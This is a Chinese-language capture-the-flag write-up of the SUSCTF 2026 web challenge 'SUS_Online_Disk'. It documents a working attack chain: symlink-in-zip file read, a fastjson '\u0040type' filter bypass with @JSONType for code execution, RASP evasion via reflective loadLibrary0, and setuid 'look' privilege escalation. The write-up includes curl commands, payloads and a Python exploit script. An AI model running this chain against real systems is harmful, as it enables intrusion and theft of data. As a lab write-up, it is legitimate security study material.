# SUSCTF@2026 275 SUS_Online_Disk — Writeup

> 赛事：SUSCTF@2026 正赛（game 9，`https://ctf.seusus.com`）· 队伍 Lucifer（team 239）· 解题时间 2026-10-17 10:2x–10:33（约 40 分钟，含一次容器 502 重开）· Web / Hard / 800

## 题目与已知条件

- **题号 / 名称 / 分类 / 难度 / 分值**：275 SUS_Online_Disk / Web·Hard / 800
- **出题人**：Ko1sh1
- **附件**：无（纯容器题，image `sus-online-disk`，端口 8080）
- **题面原文**（逐字）：

  > # SUS Online Disk
  > SUS 内部的文档归档服务。
  > 基于 Spring Boot + fastjson，支持上传 ZIP/JAR 归档，实现是 zip -o 式的解压，并允许在归档里预先安排任意目标路径删除。
  > 系统还有最新版的、基于强隔离的 ko1sh1 RASP，想拿下肯定没那么容易了。
  > 出题人：Ko1sh1

- **Flag 格式要求**：小写前缀 `susctf{...}`

## 关键事实（初始盘点）

| # | 动作 | 回显/观察 | 结论 |
|---|---|---|---|
| 1 | `GET /` + `/js/disk.js` | API：`/api/files`、`/api/file?name=`、`/api/download?name=`、`/api/delete`、`/api/upload` | 功能面清晰 |
| 2 | 上传 zip 后 `GET /api/files` | 返回树，节点的 `size` = 目标 stat | 存在「虚拟根 + 符号链接」模型 |
| 3 | `GET /api/file?name=proc/maps` | 200，18,629 B 的 `/proc/self/maps` 原文 | **存在内置的 `proc` 虚拟目录（→/proc/self）** |
| 4 | `GET /api/file?name=links/passwdlink`（上传过 `x -> /etc/passwd` 的 zip） | 200，737 B 的 `/etc/passwd` | **符号链接条目的 target 不校验（只要在 LINK_OK 白名单）** |
| 5 | `GET /api/file?name=proc/cmdline` | `java -Xmx320m -Xbootclasspath/a:/app/ko1sh1-rasp.jar -javaagent:/app/ko1sh1-rasp.jar -Dloader.path=/app/uploads -cp /app/uploads:/app/server.jar org.springframework.boot.loader.PropertiesLauncher -Dserver.port=8080` | **`/app/uploads` 在 classpath 根** ← 全题钥匙 |
| 6 | `x -> /flag` 登记后 `GET /api/file?name=…` | stat `length=30` 成功，读取 `AccessDeniedException`；`/api/download` 返回专门 403 页「运行身份 sus / 需要 root」 | `/flag` 是 **0400 root-only**；提示必须提权 |
| 7 | `GET /api/file?name=proc/status` | `Uid: 1000 1000 1000 1000`，`Pid: 1` | 进程 uid=1000、容器内唯一进程 |
| 8 | 通过链接下载 `x -> /app/server.jar`、`x -> /app/ko1sh1-rasp.jar` | 21,500,931 B + 757,272 B | 源码可直接 jadx 反编译审计 |

## 关键假设（可证伪）

| # | 假设 | 验证方式 | 结论 |
|---|---|---|---|
| 1 | 用 `../` 路径穿越直接读 `/flag` | `GET /api/file?name=../../../flag`、zip slip 条目、`app_link/../../flag` | ❌ 证伪（normalize/白名单拦死；但**符号链接**是另一个面） |
| 2 | fastjson 的 `"@type"` 正则可以绕过 | 发 `"\u0040type":"pwn.Evil"` | ✅ **证实**（正则只看字面量，解析时键被解码为 `@type`） |
| 3 | `checkAutoType(typeName, expectClass=DeleteReq)` 会因类型不匹配拒绝 | 给 payload 类加 `@JSONType` 注解 | ✅ **证实**（命中 `jsonType` 分支**跳过 expectClass 检查并实例化** ⇒ 构造器执行） |
| 4 | 需要 zip-slip 才能把 class 落进 classpath | 看 cmdline 的 `-Dloader.path=/app/uploads` | ❌ 证伪（上传目录本身就是 classpath 根，**正常解压即可**） |
| 5 | RASP 能拦一切 RCE | 读 RASP 源码（javassist 改写）确认只 hook 三处 | ✅ 证实但它**只拦 exec / native 库 / Spring 内存马**，不拦类加载/反射/文件 IO |
| 6 | 直接 `fork+wait` 从 JNI 起进程 | 第一版 .so 构造器里 fork+wait | ❌ 证伪（**打崩 JVM**，pod 自动重启、实例清空） |
| 7 | 绕 `loadLibrary0` 需要漏洞 | 反射 `ClassLoader.loadLibrary0(Object.class, File)` | ✅ **证实**（bootstrap 类 `fromClass.getClassLoader()==null` → `checkLoadLib` 直接放行） |
| 8 | 需要 root 才能读 `/flag`，得先提权 | `ls -l /` 扫描 setuid | ✅ 找到 `/usr/bin/look` = **-rwsr-xr-x root（04755）**，`look '' /flag` 空串匹配所有行 |

## 实际步骤与命令

### 1. 侦察：符号链接任意文件读

```bash
# 构造含 unix symlink 条目的 zip（target 只写白名单里的路径）
python zips.py x-link /app/server.jar      # x -> /app/server.jar
curl -F "file=@x.zip" http://127.0.0.1:18075/api/upload
curl "http://127.0.0.1:18075/api/file?name=x" -o server.jar
```

同理拿 `ko1sh1-rasp.jar`、`/proc/self/{cmdline,status,maps}`、`/etc/passwd`。

`LINK_OK` 白名单（从源码读出）：`/app/server.jar`、`/app/ko1sh1-rasp.jar`、
`/proc/self/cmdline`、`/proc/1/cmdline`、`/proc/self/status`、`/proc/self/maps`、`/etc/passwd`、`/flag`。

### 2. 源码审计（jadx）

应用仅 5 个类：`App`、`DiskController`、`DiskTool`、`DeleteReq`、`Node`；
Spring Boot 2.7.18 / **fastjson 1.2.83** / commons-compress 1.28.0 / Java 8u504。

- `DiskTool.unzip`：entry 名 `\`→`/`、拦 `..` 与前导 `/`，`dest.normalize().startsWith(dir)` 是**字符串**判断；**unix symlink 的 target 完全不校验**。
- `DiskTool.register/serveable`：`DIGEST` map，文件记 `FILE:sha256`，链接记 `LINK:target`（必须在 `LINK_OK`）。
- `DiskController.delete`：`JSON.parseObject(body, DeleteReq.class)`，只用正则 `"@type"\s*:` 拦字面量。

RASP（`org/ko1sh1/rasp/*`，javassist 改写）只做三件事：

1. `UNIXProcess.forkAndExec` 改名 + Java wrapper `Policy.checkExec`（**禁 exec**）；
2. `ClassLoader.loadLibrary0`/`NativeLibrary` 插 `checkLoadLib`（**禁 native 库**，但 `fromClass == null || fromClass.getClassLoader() == null` 直接放行）；
3. Spring MVC 内部基线比对（**防内存马**）。

⇒ 不拦类加载、反射、文件 IO。

### 3. fastjson 实例化 RCE（uid 1000）

构造 classpath 类 `pwnN.Evil`（带 `@JSONType`，构造器里 dump env/proc/FS 并把结果注册回 `DiskTool.DIGEST`）：

```bash
# pwnN.zip 里放 pwnN/Evil.class
curl -F "file=@pwnN.zip" http://127.0.0.1:18075/api/upload
curl -X POST http://127.0.0.1:18075/api/delete \
     -H 'Content-Type: application/json' \
     -d '{"paths":[],"\u0040type":"pwnN.Evil"}'
curl "http://127.0.0.1:18075/api/file?name=leak.txt"
```

要点：
- `\u0040type` 绕过正则，fastjson 解码后走 `checkAutoType(typeName, expectClass=DeleteReq)`；
- `@JSONType` 类走 `jsonType` 分支（读过 class 资源发现注解后跳过可赋值性检查）→ 实例化 → 构造器执行；
- 同一类名第二次会被 fastjson 的 mapping 缓存按 expectClass 拦（`type not match`）⇒ 每次换类名（`pwn1`…`pwnZ2`）；
- 构造器里通过反射把 `leak.txt -> FILE:<sha256>` 塞进 `DiskTool.DIGEST`，再用 `/api/file` 读回（`serveable` 只查 DIGEST + sha256）。

第一发 dump 结果：uid=1000、`/flag` 0400 root、env 无 `GZCTF_FLAG`、容器只有 pid1、setuid 清单
`/usr/bin/look 04755`、`/usr/bin/wall 02755`、`/usr/sbin/unix_chkpwd 02755`。

### 4. RASP 绕过 + setuid 提权

- **教训**：第一版 .so 在 JNI 构造器里 `fork+wait` → **JVM 崩**、pod 重启、实例文件清空。
- 改用无害验证：反射 `ClassLoader.loadLibrary0(Object.class, File)` → `checkLoadLib` 因 bootstrap 类放行 → dlopen 成功（`loadLibrary0=true`）。
- 最终 .so 用 **`posix_spawn("/bin/sh","-c", <cmd>)`**（glibc 用 clone/vfork，多线程安全、不 wait 子进程），stdout/stderr 重定向到 `/app/uploads/zz/exec_out.txt`。
- 命令：`/usr/bin/look '' /flag`（setuid root，空串匹配所有行）⇒ root 读旗。
- Java payload `sleep(1.2s)` 后读 `exec_out.txt` → 写 `leak.txt` → 注册 → 读回。

```bash
curl "http://127.0.0.1:18075/api/file?name=leak.txt"
# [look-empty]
# susctf{sUS_dl5k1bd07570f5db01}rc=0
# [look-f]
# susctf{sUS_dl5k1bd07570f5db01}rc=0
```

## 证据与产物路径

| 文件 | 内容 |
|---|---|
| `exp/seusus-ctf/chal9/275/raw/101235_…_proc_cmdline_200.bin` | JVM 启动参数（loader.path / agent） |
| `exp/seusus-ctf/chal9/275/raw/101250_api_files_200.bin` | 符号链接树（size=目标 stat） |
| `exp/seusus-ctf/chal9/275/server.jar` / `app_src/` | 应用源码（jadx） |
| `exp/seusus-ctf/chal9/275/rasp.jar` / `rasp_src/` | RASP 源码（jadx，含 `Policy.java`） |
| `exp/seusus-ctf/chal9/275/raw/run_102715_pwn1_leak.bin` | 第一发 RCE dump（env/proc/FS/setuid） |
| `exp/seusus-ctf/chal9/275/raw/stage2_pwnZ2_leak.bin` | **flag 原始回显**（632 B） |
| `exp/seusus-ctf/chal9/275/flag.txt` | `susctf{sUS_dl5k1bd07570f5db01}`（30 B） |
| `exp/seusus-ctf/chal9/275/SOLVED.md` | 原始解题记录 |

台账：`flag-ledger.md`（275 行）。

## 有效路线

`符号链接任意文件读 → 下载 server.jar/RASP jar 源码 → 发现 -Dloader.path=/app/uploads（classpath 根）→ @JSONType + "\u0040type" 绕 fastjson → 构造器 RCE(uid1000) → 反射 loadLibrary0(Object.class) 走 bootstrap 白名单绕 RASP 禁 native → JNI posix_spawn 执行 setuid /usr/bin/look '' /flag → root 读旗 → 注册 leak 文件读回`

## 失败与调整

- **zip-slip 写穿任意路径** → `dest.normalize().startsWith(dir)` + `..` 过滤挡住；且**不需要**（uploads 就是 classpath 根）。
- **JNI 里 fork+wait** → JVM 崩、pod 重启、实例清空。
  ⇒ 调整：`posix_spawn` 不 wait，后台异步执行，Java 侧 sleep 后读输出。
- **`System.load`/`loadLibrary0` 直接调** → 被 `checkLoadLib` 拦。
  ⇒ 调整：反射传 `fromClass=Object.class`（bootstrap，classloader==null）走放行分支。
- **第一个 `@type` payload 第二次失败** → fastjson 按 expectClass 缓存了类名。
  ⇒ 调整：每次换新类名/包名（`pwn1`…`pwnZ2`）。
- **想走 env 拿 GZCTF_FLAG** → `/proc/1/environ` 与 `System.getenv()` 都没有（启动脚本 `unset` 了）。
  ⇒ 调整：回到 `/flag` + setuid 提权路线。

## 结果及验证方法

- **结果**：`susctf{sUS_dl5k1bd07570f5db01}`（30 字节）
- **验证**：
  1. **真实执行回显 ×2**：`[look-empty]` 与 `[look-f]` 两段独立输出完全一致；
  2. **字节级**：`len=30`，hex `7375736374667b7355535f646c356b31626430373537306635646230317d`；
  3. **独立旁证**：事先用 `/api/file` 拿到的 `/flag` stat `length=30` 与 flag 长度吻合；
  4. **权限链自证**：`ls -l /flag` = `-rw------- 1 root root 30`、`/usr/bin/look` = `-rwsr-xr-x 1 root root`、`whoami` = `uid=1000(sus)`，`cat /flag` 与 `look` 走 stdin 均 `Permission denied`，只有 setuid `look` 成功。
- 已按题面要求以小写前缀提交（平台 accepted）。

## exp

```python
#!/usr/bin/env python3
"""275 SUS_Online_Disk —— fastjson @JSONType 实例化 RCE + RASP loadLibrary0 白名单 + setuid look 提权。
依赖：本目录 zips.py（构造 zip）、agent/{safe.c,spawn.c}（JNI .so）、payload/loader/pwnZ*/Evil.java。
"""
import os, subprocess, zipfile, hashlib, json, time

BASE = os.environ.get("SUS_BASE", "http://127.0.0.1:18075")

def sh(*a, **kw):
    r = subprocess.run(["curl.exe", "-s", "--noproxy", "*", *a], capture_output=True, text=True,
                       encoding="utf-8", errors="replace", **kw)
    return r.stdout

def upload(zip_path):
    return sh("-F", f"file=@{zip_path}", f"{BASE}/api/upload")

def trigger(class_name):
    body = json.dumps({"paths": [], "\u0040type": class_name}, ensure_ascii=False)
    # 注意：这里要发的是字面量 \u0040 转义序列，不是 '@'
    body = '{"paths":[],"\\u0040type":"%s"}' % class_name
    return sh("-X", "POST", "-H", "Content-Type: application/json", "--data-binary", body,
              f"{BASE}/api/delete")

def read_file(name):
    return sh(f"{BASE}/api/file?name={name}")

if __name__ == "__main__":
    # 1) 上传恶意 class（pwnZ2 是最终成功的类名；Evil.java 里含 loadLibrary0 + posix_spawn）
    print(upload("pwnZ2.zip"))
    # 2) 触发构造器（每次换新类名，避免 fastjson 缓存）
    print(trigger("pwnZ2.Evil"))
    # 3) 读回 payload 注册的 leak
    time.sleep(1.5)
    leak = read_file("leak.txt")
    print(leak)
    # 期望在 leak 里看到:
    # [look-empty]
    # susctf{sUS_dl5k1bd07570f5db01}rc=0
```

## 复盘 checklist

- [x] 题面逐字、容器/端口/启动参数记录
- [x] 关键假设都有判定实验与结论（✅/❌）
- [x] flag 逐字来自真实执行输出（两次独立回显一致），长度/hex 与 `/flag` stat 交叉核对
- [x] 证据文件路径齐全（原始响应字节都在 `raw/`）
- [x] 手法已沉淀 `kb\own\手法库.md`（fastjson `\u0040type`+`@JSONType`、RASP `loadLibrary0` bootstrap 白名单、setuid `look` 读旗）
- [x] 死路已沉淀 `kb\own\死路库.md`（zip-slip 穿越、JNI fork+wait 打崩 JVM、`System.load` 直调、env 找 GZCTF_FLAG、同类名二次触发）
